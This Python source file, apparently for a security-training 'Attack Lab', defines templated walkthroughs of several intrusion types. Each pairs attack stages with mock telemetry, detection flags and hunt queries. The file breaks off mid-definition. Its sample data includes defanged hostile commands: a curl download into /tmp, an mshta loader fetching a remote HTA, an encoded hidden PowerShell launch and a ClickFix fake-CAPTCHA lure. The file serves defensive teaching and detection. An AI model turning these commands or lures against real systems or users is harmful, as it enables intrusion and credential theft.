"""Attack Lab archetypes: reusable v2 walkthrough skeletons (diagram, analyst cards, mockups, telemetry, hunts).

An archetype is filled with facts ({product}, {vendor}, {cve}, {host}, ...) to produce an AttackLabEntry v2. Curated
entries use an archetype plus hand-written overrides; on-demand generation uses an archetype plus facts gathered from
KEV / NVD / feeds / research (offline), optionally rewritten by the LLM. Everything passes app/attack_lab_sanitize.py.

All example hosts are *.example, all IPs are documentation ranges, payloads are truncated or redacted.
"""

from __future__ import annotations

import copy
import string

STAGE_IDS = ["initial_access", "execution_evasion", "persistence_privesc", "c2_lateral", "impact_exfil"]
STAGE_LABELS = {"initial_access": "Initial Access", "execution_evasion": "Execution & Evasion", "persistence_privesc": "Persistence & PrivEsc",
                "c2_lateral": "C2 & Lateral Movement", "impact_exfil": "Impact / Exfiltration"}


class _Facts(dict):
    def __missing__(self, key):  # unknown placeholders stay readable instead of raising
        return f"<{key}>"


def fill(obj, facts: dict):
    """Recursively format every string in `obj` with `facts` (missing keys render as <key>)."""
    f = _Facts(facts)
    if isinstance(obj, str):
        try:
            return string.Formatter().vformat(obj, (), f)
        except (ValueError, IndexError):
            return obj
    if isinstance(obj, list):
        return [fill(x, facts) for x in obj]
    if isinstance(obj, dict):
        return {k: fill(v, facts) for k, v in obj.items()}
    return obj


def _n(id_, kind, boundary, label, col, stage=None, action=None, techniques=()):
    return {"id": id_, "kind": kind, "boundary": boundary, "label": label, "col": col, "stage": stage, "action": action,
            "techniques": list(techniques)}


def _e(id_, a, b, stage, label="", style="attack"):
    return {"id": id_, "from": a, "to": b, "stage": stage, "label": label, "style": style}


def _t(*pairs):
    return [{"id": pairs[i], "name": pairs[i + 1]} for i in range(0, len(pairs), 2)]


def _stage(stage, techniques, analogy, points, blind_spot, sectors, visual, before, after, gains, business, telemetry, hints):
    return {"stage": stage, "label": STAGE_LABELS[stage], "techniques": techniques,
            "concept": {"analogy": analogy, "points": points, "blind_spot": blind_spot, "prime_sectors": sectors},
            "visual": visual, "impact": {"before": before, "after": after, "gains": gains, "business": business},
            "telemetry": telemetry, "hunt_hints": hints}


# --------------------------------------------------------------------------------------------------------------------
# 1. Public web application, unauthenticated RCE (Drupal, PHP runtimes, SAP portals, ...)
# --------------------------------------------------------------------------------------------------------------------

WEB_APP_RCE = {
    "id": "web_app_rce", "label": "Public web application RCE",
    "technologies": ["php"], "telemetry_categories": ["web_access", "edr_process"],
    "diagram": {
        "nodes": [
            _n("scanner", "attacker", "attacker_infra", "Mass scanner", 0),
            _n("webapp", "server", "internal_network", "{product} ({host})", 1, 1, "Crafted request to {path}", ["T1190"]),
            _n("runtime", "server", "internal_network", "Web server process", 2, 2, "Server runs attacker code", ["T1059"]),
            _n("shell", "server", "internal_network", "Web shell / new admin", 3, 3, "Foothold survives patching", ["T1505.003"]),
            _n("c2", "attacker", "external", "Operator C2", 4, 4, "Commands over HTTPS", ["T1071.001"]),
            _n("db", "database", "internal_network", "Application database", 4, None, None),
            _n("exfil", "exfil", "external", "Data / miner / ransomware", 5, 5, "Steal data or monetise", ["T1041"]),
        ],
        "edges": [
            _e("e1", "scanner", "webapp", 1, "HTTPS 443"), _e("e2", "webapp", "runtime", 2, "in-process"),
            _e("e3", "runtime", "shell", 3, "file write"), _e("e4", "shell", "c2", 4, "HTTPS", "c2"),
            _e("e5", "runtime", "db", 5, "SQL", "data"), _e("e6", "db", "exfil", 5, "HTTPS", "data"),
        ],
    },
    "stages": [
        _stage("initial_access", _t("T1190", "Exploit Public-Facing Application"),
               "Like a shop's back door that opens if you knock in a particular rhythm: no key, no alarm, just a request the "
               "application was never meant to accept.",
               ["{product} accepts a crafted request to {path} without logging in.", "The flaw ({cve}) turns that request into "
                "code execution on the server.", "Attackers scan the internet within hours of disclosure, so any exposed, unpatched "
                "instance is a target."],
               "The request looks like ordinary HTTPS to a page that exists. Firewalls allow it, and WAF rules written before the "
               "disclosure don't recognise the parameters.", ["government", "retail", "technology_saas"],
               [{"kind": "http_request", "method": "POST", "url": "https://{host}{path}",
                 "headers": [["Host", "{host}"], ["User-Agent", "python-requests/2.32"], ["Content-Type", "application/x-www-form-urlencoded"]],
                 "body": "{exploit_param}=<payload redacted>",
                 "flags": [{"target": "url", "match": "{path}", "why": "Unauthenticated request to an endpoint that normally needs a session or setup step"},
                           {"target": "header:User-Agent", "match": "python-requests", "why": "Scripted client, not a browser"}]},
                {"kind": "log", "source": "Web server access log",
                 "lines": ['198.51.100.61 - - [27/Nov/2026:03:14:07 +0000] "POST {path} HTTP/1.1" 200 112 "-" "python-requests/2.32"'],
                 "flags": [{"target": "line:0", "match": "POST {path}", "why": "POST to {path} from an address with no prior visits"}]}],
               "Unauthenticated internet visitor", "Running code as the web server account on {host}",
               ["Code execution on the server", "Access to application config and secrets"],
               "Public site and anything it can reach are now attacker-controlled; defacement and data theft can follow within minutes.",
               [{"source": "web", "line": '198.51.100.61 "POST {path} HTTP/1.1" 200 "python-requests/2.32"'}],
               ["Requests to {path} from first-seen IPs", "Scripted user agents posting to application endpoints"]),
        _stage("execution_evasion", _t("T1059", "Command and Scripting Interpreter", "T1505.003", "Web Shell"),
               "The intruder is now working inside the kitchen using the kitchen's own knives: every tool they touch belongs "
               "to the server.",
               ["The injected code runs discovery commands (whoami, ipconfig) as the web server account.",
                "It writes a small web shell into a writable web folder so it no longer needs the vulnerability.",
                "Everything runs under a trusted, signed server process."],
               "Web servers often lack EDR, and a web server spawning a shell is rarely alerted on. The web shell is tiny and named "
               "like a cache file.", ["government", "technology_saas"],
               [{"kind": "process_tree", "nodes": [
                   {"id": "p1", "image": "{server_process}", "user": "www-data"},
                   {"id": "p2", "image": "sh", "parent": "p1", "cmd": "sh -c 'id; uname -a'", "malicious": True},
                   {"id": "p3", "image": "curl", "parent": "p2", "cmd": "curl -s hxxp://203.0.113.88/x -o /tmp/.x", "malicious": True}],
                 "flags": [{"target": "p2", "match": "sh -c", "why": "The web server should never start a shell"},
                           {"target": "p3", "match": "203.0.113.88", "why": "Download from a raw IP into /tmp"}]},
                {"kind": "file_tree", "root": "{webroot}", "entries": [
                    {"path": "index.php"}, {"path": "sites/default/files/cache.php", "note": "New PHP file in an upload folder", "malicious": True}]}],
               "Code execution through the bug only", "Interactive web shell that no longer needs the bug",
               ["Persistent remote command line", "Ability to browse the server's files"],
               "Patching now no longer evicts the attacker; incident response is required.",
               [{"source": "edr", "line": "ProcessCreate parent={server_process} image=/bin/sh cmd=\"sh -c 'id; uname -a'\""},
                {"source": "edr", "line": "FileCreate path={webroot}/sites/default/files/cache.php by {server_process}"}],
               ["Web server processes spawning shells", "New script files in upload or cache folders"]),
        _stage("persistence_privesc", _t("T1136", "Create Account", "T1068", "Exploitation for Privilege Escalation"),
               "Copying the master key: even if the door is fixed, the attacker can walk back in.",
               ["The attacker creates an application admin or local account.", "On unpatched hosts a public privilege-escalation exploit gives root/SYSTEM.",
                "Credentials from configuration files (database, API keys) are harvested."],
               "Account creation inside the application is logged only in the application's own audit log, which is rarely forwarded to the SIEM.",
               ["government", "retail"],
               [{"kind": "log", "source": "{product} audit log", "lines": ["user 'svc_backup' created with role 'administrator' by uid 0 (anonymous) from 198.51.100.61"],
                 "flags": [{"target": "line:0", "match": "uid 0 (anonymous)", "why": "Admin account created by an unauthenticated session"}]}],
               "Shell as the web server account", "Application administrator plus harvested database credentials",
               ["Admin login that survives patching", "Database and API credentials"],
               "Every record in the application database is exposed; secrets may unlock other systems.",
               [{"source": "web", "line": "{product} audit: user svc_backup created role=administrator actor=anonymous"}],
               ["Admin accounts created outside change windows", "Config files read by the web server process"]),
        _stage("c2_lateral", _t("T1071.001", "Web Protocols", "T1021", "Remote Services"),
               "The intruder sets up a phone line to their own office and starts trying other doors from the inside.",
               ["The web shell or a dropped implant calls out to an operator server over HTTPS.",
                "From the DMZ the attacker probes internal subnets and reuses harvested credentials."],
               "Outbound HTTPS from a web server is often allowed; DMZ-to-internal rules are broader than they should be.",
               ["government"],
               [{"kind": "network", "flows": [
                   {"src": "{host}", "dst": "203.0.113.88", "port": 443, "proto": "HTTPS", "bytes": "2.1 MB", "malicious": True},
                   {"src": "{host}", "dst": "10.20.4.15", "port": 445, "proto": "SMB", "malicious": True}]}],
               "Foothold on one server", "Remote control channel and reach into the internal network",
               ["Operator console on the server", "Internal targets in reach"],
               "A single public site becomes the entry point to the internal network.",
               [{"source": "firewall", "line": "allow src={host} dst=203.0.113.88 dport=443 bytes_out=2.1MB"}],
               ["Web servers initiating outbound connections to new IPs", "DMZ hosts connecting to internal SMB/RDP"]),
        _stage("impact_exfil", _t("T1041", "Exfiltration Over C2 Channel", "T1496", "Resource Hijacking"),
               "The burglar leaves with the filing cabinet, or quietly runs a generator off your electricity.",
               ["Customer data is dumped from the application database and sent out over HTTPS.",
                "Mass-exploitation crews install crypto miners; targeted crews stage ransomware."],
               "Data leaves over the same HTTPS the site always uses; a miner shows up only as CPU load.",
               ["retail", "technology_saas"],
               [{"kind": "log", "source": "Database audit", "lines": ["SELECT * FROM users  -- 184,210 rows read by web app account at 03:41 UTC"],
                 "flags": [{"target": "line:0", "match": "184,210 rows", "why": "Full-table read by the application account at night"}]}],
               "Control of the server", "Copies of the customer database / monetised compute",
               ["Customer records", "Compute for mining"], "Breach notification, regulatory exposure and site downtime.",
               [{"source": "edr", "line": "Process /tmp/.x cpu=97% connections=pool.mining.example:443"}],
               ["Large outbound transfers from web servers", "Sustained high CPU from binaries in /tmp"]),
    ],
    "hunt_queries": [
        {"category": "web_access", "language": "spl", "title": "Exploit requests to {product}",
         "body": "{src:web_access} earliest=-14d method=POST uri_path=\"{path}*\"\n| stats count values(useragent) AS ua values(status) AS status BY clientip"},
        {"category": "edr_process", "language": "sigma", "title": "Web server spawning a shell",
         "body": "title: Web server spawning a shell ({product})\nstatus: experimental\nlogsource:\n  category: process_creation\n"
                 "detection:\n  selection:\n    ParentImage|endswith:\n      - '/httpd'\n      - '/php-fpm'\n      - '/java'\n      - '\\w3wp.exe'\n"
                 "    Image|endswith:\n      - '/sh'\n      - '/bash'\n      - '\\cmd.exe'\n      - '\\powershell.exe'\n  condition: selection\nlevel: high\n"
                 "tags:\n  - attack.t1190\n  - attack.t1505.003"},
    ],
}

# --------------------------------------------------------------------------------------------------------------------
# 2. Edge appliance (VPN, UC portal, gateway) exploit chain
# --------------------------------------------------------------------------------------------------------------------

EDGE_DEVICE = {
    "id": "edge_device", "label": "Edge appliance exploit chain",
    "technologies": [], "telemetry_categories": ["firewall", "edr_network"],
    "diagram": {
        "nodes": [
            _n("attacker", "attacker", "attacker_infra", "Attacker VPS", 0),
            _n("edge", "edge_device", "internal_network", "{product} portal ({host})", 1, 1, "Auth bypass on {path}", ["T1190"]),
            _n("upload", "edge_device", "internal_network", "Appliance shell", 2, 2, "Upload → code execution", ["T1505.003"]),
            _n("persist", "edge_device", "internal_network", "Startup script / admin", 3, 3, "Survives reboot", ["T1554"]),
            _n("internal", "server", "internal_network", "Internal servers", 4, 4, "Pivot with stolen creds", ["T1021"]),
            _n("exfil", "exfil", "external", "Data out / ransomware", 5, 5, "Steal data or stage ransomware", ["T1041"]),
        ],
        "edges": [_e("e1", "attacker", "edge", 1, "HTTPS 443"), _e("e2", "edge", "upload", 2, "file upload"),
                  _e("e3", "upload", "persist", 3, "write"), _e("e4", "persist", "internal", 4, "SMB / LDAP"),
                  _e("e5", "internal", "exfil", 5, "HTTPS", "data"), _e("e6", "persist", "attacker", 4, "TLS", "c2")],
    },
    "stages": [
        _stage("initial_access", _t("T1190", "Exploit Public-Facing Application"),
               "The security guard's own booth has a window that opens from the outside.",
               ["{product} exposes a management or user portal to the internet.", "{cve}: a crafted path reaches pages that should require login.",
                "Edge devices are prized because they sit on both sides of the firewall."],
               "There is no EDR on the appliance and its logs are often not forwarded, so the SOC sees only allowed HTTPS to its own device.",
               ["government", "banking_finance", "healthcare"],
               [{"kind": "http_request", "method": "GET", "url": "https://{host}{path}",
                 "headers": [["Host", "{host}"], ["User-Agent", "Mozilla/5.0 (compatible)"]],
                 "flags": [{"target": "url", "match": "{path}", "why": "Path traversal / admin servlet reached without a session"}]}],
               "Internet scanner", "Unauthenticated access to {product} admin functions",
               ["Read access to appliance files", "Admin functions without login"],
               "The perimeter device itself is compromised; its trust is now the attacker's.",
               [{"source": "web", "line": '198.51.100.17 "GET {path} HTTP/1.1" 200 "Mozilla/5.0 (compatible)"'}],
               ["Requests with traversal sequences to the appliance portal", "Admin paths requested from external IPs"]),
        _stage("execution_evasion", _t("T1505.003", "Web Shell", "T1059.004", "Unix Shell"),
               "Having opened the window, the intruder slides in a remote-controlled gadget.",
               ["A second flaw allows uploading a file to a web-reachable folder.", "The uploaded file runs as the appliance's web service.",
                "Chaining both bugs turns read access into full code execution."],
               "Appliance file systems are a black box to most SOCs; integrity checks run only when the vendor ships a tool.",
               ["government", "healthcare"],
               [{"kind": "http_request", "method": "POST", "url": "https://{host}{upload_path}",
                 "headers": [["Content-Type", "multipart/form-data; boundary=----x"]], "body": 'filename="upd.jsp"\n<file body redacted>',
                 "flags": [{"target": "body", "match": "upd.jsp", "why": "Executable script uploaded through a file feature"}]},
                {"kind": "file_tree", "root": "/opt/{product_slug}/webapps", "entries": [
                    {"path": "portal/index.jsp"}, {"path": "portal/upd.jsp", "note": "Uploaded script, not in the vendor build", "malicious": True}]}],
               "Read access to admin pages", "Remote code execution on the appliance",
               ["Root or service shell on the appliance"], "Attackers can now read traffic and credentials passing through the device.",
               [{"source": "web", "line": '198.51.100.17 "POST {upload_path} HTTP/1.1" 200 multipart filename=upd.jsp'}],
               ["Uploads of .jsp/.php/.sh files to the appliance", "Requests to newly created script files"]),
        _stage("persistence_privesc", _t("T1554", "Compromise Host Software Binary", "T1136", "Create Account"),
               "The gadget is wired into the building's power so it restarts with the lights.",
               ["A startup script or modified binary re-launches the implant after reboots.", "A hidden admin account is added to the appliance."],
               "Patching the appliance may not remove changes made before the patch; only a factory reset or vendor integrity tool does.",
               ["government"],
               [{"kind": "log", "source": "Appliance syslog", "lines": ["useradd: new user name=sysmaint, UID=0", "rc.local modified (size 142 → 391)"],
                 "flags": [{"target": "line:0", "match": "UID=0", "why": "Second root-equivalent account"}, {"target": "line:1", "match": "rc.local modified", "why": "Boot script changed outside an update"}]}],
               "Code execution until reboot", "Persistent root access that survives patching", ["Hidden admin", "Boot persistence"],
               "The device must be treated as untrusted until rebuilt.",
               [{"source": "web", "line": "appliance syslog: useradd sysmaint uid=0"}],
               ["New accounts on appliances", "Boot script changes"]),
        _stage("c2_lateral", _t("T1021", "Remote Services", "T1003", "OS Credential Dumping"),
               "From the guard booth the intruder can see every badge that swipes through.",
               ["The appliance holds service credentials (LDAP, SMTP) and sees user logins.", "Those credentials are replayed against internal servers."],
               "Connections from the appliance to internal servers are expected; reused service accounts look legitimate.",
               ["banking_finance", "government"],
               [{"kind": "network", "flows": [{"src": "{host}", "dst": "10.20.1.10", "port": 389, "proto": "LDAP", "malicious": True},
                                              {"src": "{host}", "dst": "203.0.113.140", "port": 443, "proto": "TLS", "bytes": "640 KB", "malicious": True}]}],
               "Control of the edge device", "Valid internal credentials and a C2 channel", ["Service account credentials", "Internal reach"],
               "The compromise spreads from the perimeter into the core network.",
               [{"source": "firewall", "line": "allow src={host} dst=203.0.113.140 dport=443 app=ssl bytes_out=640KB"}],
               ["Appliances talking to new external IPs", "Service accounts logging in from the appliance to new hosts"]),
        _stage("impact_exfil", _t("T1041", "Exfiltration Over C2 Channel", "T1486", "Data Encrypted for Impact"),
               "The burglar now has building access and can take whatever is most valuable.",
               ["Voicemail, recordings or mailbox data are copied out.", "Ransomware crews use the access to stage encryption."],
               "Exfiltration blends into the appliance's normal HTTPS.", ["healthcare", "government"],
               [{"kind": "log", "source": "Firewall", "lines": ["{host} → 203.0.113.140:443 3.4 GB over 6 hours (baseline 40 MB/day)"],
                 "flags": [{"target": "line:0", "match": "3.4 GB", "why": "Outbound volume 80x the appliance baseline"}]}],
               "Foothold and credentials", "Stolen data and ransomware staging", ["Sensitive communications", "Domain access"],
               "Regulatory breach reporting and possible outage of communications services.",
               [{"source": "firewall", "line": "{host} bytes_out 3.4GB dst=203.0.113.140"}],
               ["Outbound volume spikes from appliances"]),
    ],
    "hunt_queries": [
        {"category": "firewall", "language": "spl", "title": "{product}: outbound connections from the appliance",
         "body": "{src:firewall} earliest=-30d src IN ({assets}) action=allowed\n| stats sum(bytes_out) AS out dc(dest) AS dests BY src dest dest_port\n| sort - out"},
    ],
}

# --------------------------------------------------------------------------------------------------------------------
# 3. ClickFix / user-executed lure
# --------------------------------------------------------------------------------------------------------------------

PHISHING_CLICKFIX = {
    "id": "phishing_clickfix", "label": "User lure (ClickFix / fake CAPTCHA)",
    "technologies": ["ms-windows"], "telemetry_categories": ["edr_process", "edr_network"],
    "diagram": {
        "nodes": [
            _n("site", "attacker", "attacker_infra", "Fake CAPTCHA site", 0),
            _n("browser", "browser", "user_device", "Browser lure", 1, 1, "User pastes command into Run", ["T1204.004"]),
            _n("run", "endpoint", "user_device", "Run → mshta → PowerShell", 2, 2, "Payload drop & evasion", ["T1218.005", "T1059.001"]),
            _n("registry", "endpoint", "user_device", "Registry Run key / task", 3, 3, "Persistence", ["T1547.001"]),
            _n("c2", "attacker", "external", "{malware} C2", 4, 4, "Remote control", ["T1071.001"]),
            _n("exfil", "exfil", "external", "Stolen cookies & passwords", 5, 5, "Impact", ["T1555.003", "T1539"]),
        ],
        "edges": [_e("e1", "site", "browser", 1, "HTTPS"), _e("e2", "browser", "run", 2, "clipboard"),
                  _e("e3", "run", "registry", 3, "reg write"), _e("e4", "registry", "c2", 4, "TLS 7707", "c2"),
                  _e("e5", "run", "exfil", 5, "HTTP POST", "data")],
    },
    "stages": [
        _stage("initial_access", _t("T1204.004", "User Execution: Malicious Copy and Paste", "T1189", "Drive-by Compromise"),
               "A stranger hands you a note saying \"read this aloud to open the door\", and you do. The user unlocks the door themselves.",
               ["A compromised or look-alike site shows a fake CAPTCHA.", "JavaScript silently puts a command on the clipboard.",
                "The page tells the user: Win+R, Ctrl+V, Enter."],
               "Nothing is downloaded and no attachment passes the mail gateway. The process starts from explorer.exe, exactly as if the user typed a command.",
               ["healthcare", "retail", "banking_finance"],
               [{"kind": "browser", "url": "https://verify-cdn.example/captcha", "url_flag": "verify-cdn.example",
                 "url_why": "Look-alike domain: no real CAPTCHA ever asks you to run a command", "title": "Just a moment…",
                 "body": {"type": "captcha", "heading": "Verify you are human", "lines": ["1. Press Windows + R", "2. Press CTRL + V", "3. Press Enter"], "button": "I'm not a robot"}},
                {"kind": "log", "source": "Clipboard contents (defanged, non-functional)",
                 "lines": ["mshta hxxps://verify-cdn[.]example/captcha.hta   # I am not a robot - reCAPTCHA ID: 7731"],
                 "flags": [{"target": "line:0", "match": "mshta hxxps", "why": "mshta fetching a remote HTA: the CAPTCHA is a loader"},
                           {"target": "line:0", "match": "# I am not a robot", "why": "Comment pads the Run box so the user sees only friendly text"}]}],
               "Anonymous website visitor", "Code running as the logged-on user", ["User-level code execution"],
               "One click from any employee starts an infection that bypasses email security entirely.",
               [{"source": "sysmon", "event_id": "1", "line": "ParentImage=explorer.exe Image=mshta.exe CommandLine=\"mshta hxxps://verify-cdn[.]example/captcha.hta # I am not a robot\""},
                {"source": "sysmon", "event_id": "13", "line": "TargetObject=HKU\\…\\Explorer\\RunMRU\\a Details=\"mshta hxxps://verify-cdn[.]example/…\""}],
               ["explorer.exe spawning mshta/powershell with a URL", "RunMRU values containing URLs or CAPTCHA wording"]),
        _stage("execution_evasion", _t("T1218.005", "System Binary Proxy Execution: Mshta", "T1059.001", "PowerShell", "T1027", "Obfuscated Files or Information"),
               "The intruder borrows the building's own maintenance van, so nobody looks twice.",
               ["mshta.exe fetches an HTA that launches hidden, encoded PowerShell.", "PowerShell downloads a ZIP to %TEMP% and starts the stealer.",
                "Every binary involved is signed by Microsoft."],
               "Signed system binaries run the payload, and the encoded command only becomes readable at runtime.",
               ["technology_saas", "government"],
               [{"kind": "process_tree", "nodes": [
                   {"id": "p1", "image": "explorer.exe", "user": "CORP\\j.doe"},
                   {"id": "p2", "image": "mshta.exe", "parent": "p1", "cmd": "mshta hxxps://verify-cdn[.]example/captcha.hta", "malicious": True},
                   {"id": "p3", "image": "powershell.exe", "parent": "p2", "cmd": "powershell.exe -w h -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0A…[truncated]", "malicious": True},
                   {"id": "p4", "image": "Setup.exe", "parent": "p3", "cmd": "%TEMP%\\upd\\Setup.exe", "malicious": True}],
                 "flags": [{"target": "p2", "match": "hxxps://", "why": "mshta with a remote URL is almost never legitimate"},
                           {"target": "p3", "match": "-w h", "why": "Hidden window"}, {"target": "p3", "match": "-enc", "why": "Base64-encoded command hides the real script"}]}],
               "User-level code execution", "Stealer running in memory with a dropped loader", ["Running {malware} payload"],
               "The workstation is now infected; every credential typed or stored on it is at risk.",
               [{"source": "sysmon", "event_id": "1", "line": "ParentImage=mshta.exe Image=powershell.exe CommandLine=\"powershell.exe -w h -nop -ep bypass -enc SQBFAFgA…\""},
                {"source": "security", "event_id": "4104", "line": "ScriptBlockText=\"… Expand-Archive … Start-Process $env:TEMP\\upd\\Setup.exe\""}],
               ["mshta.exe spawning powershell.exe", "PowerShell -enc launched by mshta or explorer"]),
        _stage("persistence_privesc", _t("T1547.001", "Registry Run Keys / Startup Folder", "T1053.005", "Scheduled Task"),
               "The intruder hides a spare key under the doormat so they come back every morning.",
               ["The RAT copies itself to %APPDATA% under a system-sounding name.", "A Run key or logon task restarts it at every sign-in.",
                "No admin rights are needed for the stealer's goals."],
               "HKCU Run keys are written by many legitimate updaters; names like \"OneDriveSync\" blend in.", ["banking_finance", "retail"],
               [{"kind": "log", "source": "Registry (Sysmon 13)",
                 "lines": ["HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync = %APPDATA%\\Synaptics\\svchost.exe"],
                 "flags": [{"target": "line:0", "match": "Synaptics\\svchost.exe", "why": "svchost.exe outside System32, under a vendor-looking folder"}]}],
               "Running until reboot", "Restarts at every logon", ["Durable access to the workstation"],
               "Clean-up now requires removing persistence, not just killing a process.",
               [{"source": "sysmon", "event_id": "13", "line": "TargetObject=HKU\\…\\Run\\OneDriveSync Details=C:\\Users\\j.doe\\AppData\\Roaming\\Synaptics\\svchost.exe"}],
               ["Run keys pointing to system binary names outside System32", "Scheduled tasks running from AppData"]),
        _stage("c2_lateral", _t("T1071.001", "Web Protocols", "T1573", "Encrypted Channel"),
               "The spare key comes with a walkie-talkie back to the burglar's van.",
               ["{malware} keeps a TLS session to its controller on a high port.", "Stealer modules post collected data to a /c2sock-style path."],
               "TLS on non-standard ports from workstations is common in flat networks, and self-signed certificates are rarely inspected.",
               ["healthcare", "government"],
               [{"kind": "network", "flows": [{"src": "WS-0412", "dst": "203.0.113.50", "port": 7707, "proto": "TLS", "bytes": "18 KB/h", "malicious": True}]},
                {"kind": "http_request", "method": "POST", "url": "http://203.0.113.50/c2sock", "headers": [["Content-Type", "application/x-www-form-urlencoded"]],
                 "body": "hwid=…&build=…&data=UEsDBBQAAAAI…[truncated]",
                 "flags": [{"target": "url", "match": "/c2sock", "why": "Known stealer check-in path"}, {"target": "body", "match": "UEsDB", "why": "Base64 ZIP of stolen files"}]}],
               "Infected workstation", "Live remote control channel", ["Remote desktop / keylogging"],
               "The operator can watch the user and sell the access.",
               [{"source": "sysmon", "event_id": "3", "line": "Image=…\\Roaming\\Synaptics\\svchost.exe DestinationIp=203.0.113.50 DestinationPort=7707"}],
               ["AppData processes connecting to raw IPs on 6606/7707/8808"]),
        _stage("impact_exfil", _t("T1555.003", "Credentials from Web Browsers", "T1539", "Steal Web Session Cookie"),
               "The burglar copies every key on your keyring, including the ones to other buildings.",
               ["Browser passwords, session cookies and crypto wallets are zipped and uploaded.",
                "Stolen session cookies let attackers skip MFA on SaaS and VPN portals."],
               "Reading browser files in the user's own profile needs no privilege; cookie replay from a new IP looks like travel.",
               ["banking_finance", "technology_saas"],
               [{"kind": "log", "source": "Identity provider", "lines": ["Session cookie for j.doe reused from 192.0.2.77 (new ASN) 14 min after workstation alert"],
                 "flags": [{"target": "line:0", "match": "192.0.2.77 (new ASN)", "why": "Same session, new network: cookie theft, not travel"}]}],
               "Control of one workstation", "Valid sessions for the user's SaaS, mail and VPN",
               ["Browser passwords", "Session cookies (MFA bypass)", "Crypto wallets"],
               "Account takeover across cloud services; business email compromise and data theft follow.",
               [{"source": "edr", "line": "FileRead process=svchost.exe (AppData) path=…\\Chrome\\User Data\\Default\\Login Data"}],
               ["Non-browser processes reading Login Data / Cookies", "Session reuse from a new ASN after an endpoint alert"]),
    ],
    "hunt_queries": [
        {"category": "edr_process", "language": "spl", "title": "Run-dialog execution of mshta / PowerShell with URLs",
         "body": "{src:edr_process} earliest=-7d parent_process_name=\"explorer.exe\" process_name IN (\"mshta.exe\",\"powershell.exe\",\"cmd.exe\")\n"
                 "  (process=\"*http*\" OR process=\"*robot*\" OR process=\"*-enc*\")\n| stats count values(process) AS cmd BY host user"},
        {"category": "edr_process", "language": "sigma", "title": "ClickFix: explorer spawning mshta with URL",
         "body": "title: ClickFix Run-dialog execution\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\n"
                 "detection:\n  selection:\n    ParentImage|endswith: '\\explorer.exe'\n    Image|endswith:\n      - '\\mshta.exe'\n      - '\\powershell.exe'\n"
                 "    CommandLine|contains:\n      - 'http'\n      - 'robot'\n  condition: selection\nlevel: high\ntags:\n  - attack.t1204.004"},
    ],
}

# --------------------------------------------------------------------------------------------------------------------
# 4-7. Supply chain sideloading, ransomware, mobile/NFC, identity/session
# --------------------------------------------------------------------------------------------------------------------

SUPPLY_CHAIN = {
    "id": "supply_chain", "label": "Trojanized installer / DLL sideloading",
    "technologies": ["ms-windows"], "telemetry_categories": ["edr_process", "edr_network"],
    "diagram": {"nodes": [
        _n("ad", "attacker", "attacker_infra", "Search ad / fake download site", 0),
        _n("dl", "browser", "user_device", "Developer downloads installer", 1, 1, "Signed EXE + extra DLL", ["T1204.002"]),
        _n("exe", "endpoint", "user_device", "Signed app loads version.dll", 2, 2, "DLL sideloading", ["T1574.002"]),
        _n("run", "endpoint", "user_device", "Run key in AppData", 3, 3, "Persistence", ["T1547.001"]),
        _n("cloud", "cloud", "external", "Cloud-hosted C2", 4, 4, "Steal tokens & keys", ["T1552.004"]),
        _n("repo", "database", "external", "Source code / CI", 5, 5, "Supply-chain impact", ["T1195.002"])],
        "edges": [_e("e1", "ad", "dl", 1, "HTTPS"), _e("e2", "dl", "exe", 2, "unzip"), _e("e3", "exe", "run", 3, "copy"),
                  _e("e4", "run", "cloud", 4, "HTTPS", "c2"), _e("e5", "cloud", "repo", 5, "git clone", "data")]},
    "stages": [],
}
RANSOMWARE = {
    "id": "ransomware", "label": "Hands-on-keyboard ransomware",
    "technologies": ["vpn", "ms-windows", "vmware-vcenter"], "telemetry_categories": ["edr_process", "windows_security", "firewall"],
    "diagram": {"nodes": [
        _n("ib", "attacker", "attacker_infra", "Access broker", 0),
        _n("vpn", "edge_device", "internal_network", "VPN without MFA", 1, 1, "Valid account logon", ["T1133", "T1078"]),
        _n("edr", "endpoint", "internal_network", "EDR killed (BYOVD)", 2, 2, "Defences disabled", ["T1562.001"]),
        _n("dc", "identity", "internal_network", "Domain admin", 3, 3, "Kerberoasting / LSASS", ["T1558.003"]),
        _n("fs", "server", "internal_network", "File servers / ESXi", 4, 4, "Push encryptor, rclone", ["T1570", "T1567.002"]),
        _n("impact", "exfil", "external", "Encrypted estate + leak site", 5, 5, "Partial encryption", ["T1486", "T1490"])],
        "edges": [_e("e1", "ib", "vpn", 1, "SSL VPN"), _e("e2", "vpn", "edr", 2, "RDP"), _e("e3", "edr", "dc", 3, "Kerberos"),
                  _e("e4", "dc", "fs", 4, "SMB / GPO"), _e("e5", "fs", "impact", 5, "rclone HTTPS", "data")]},
    "stages": [],
}
MOBILE_NFC = {
    "id": "mobile_nfc", "label": "Mobile banking trojan / NFC relay",
    "technologies": ["android", "mobile-banking"], "telemetry_categories": ["proxy", "mobile_mdm"],
    "diagram": {"nodes": [
        _n("sms", "attacker", "attacker_infra", "Smishing SMS", 0),
        _n("phone", "mobile", "user_device", "Fake bank app", 1, 1, "Sideloaded APK", ["T1660"]),
        _n("tap", "mobile", "user_device", "Card tap + PIN", 2, 2, "Input capture", ["T1417"]),
        _n("perm", "mobile", "user_device", "Accessibility / admin", 3, 3, "Resist removal", ["T1626.001"]),
        _n("relay", "attacker", "external", "Relay server", 4, 4, "NFC relay", ["T1437.001"]),
        _n("atm", "exfil", "external", "ATM cash-out", 5, 5, "Financial theft", ["T1657"])],
        "edges": [_e("e1", "sms", "phone", 1, "link"), _e("e2", "phone", "tap", 2, "NFC"), _e("e3", "tap", "perm", 3, ""),
                  _e("e4", "perm", "relay", 4, "TLS", "c2"), _e("e5", "relay", "atm", 5, "APDU relay", "data")]},
    "stages": [],
}
IDENTITY = {
    "id": "identity_session", "label": "Identity / session takeover",
    "technologies": ["ms-entra", "okta"], "telemetry_categories": ["web_access", "email_trace"],
    "diagram": {"nodes": [
        _n("aitm", "attacker", "attacker_infra", "Adversary-in-the-middle site", 0),
        _n("login", "browser", "user_device", "Real login, proxied", 1, 1, "Phishing link", ["T1566.002"]),
        _n("token", "identity", "external", "Session token stolen", 2, 2, "MFA satisfied by victim", ["T1557", "T1539"]),
        _n("rule", "cloud", "external", "Inbox rule / OAuth app", 3, 3, "Persistence", ["T1098", "T1564.008"]),
        _n("mail", "cloud", "external", "Mailbox & SaaS", 4, 4, "Internal phishing", ["T1534"]),
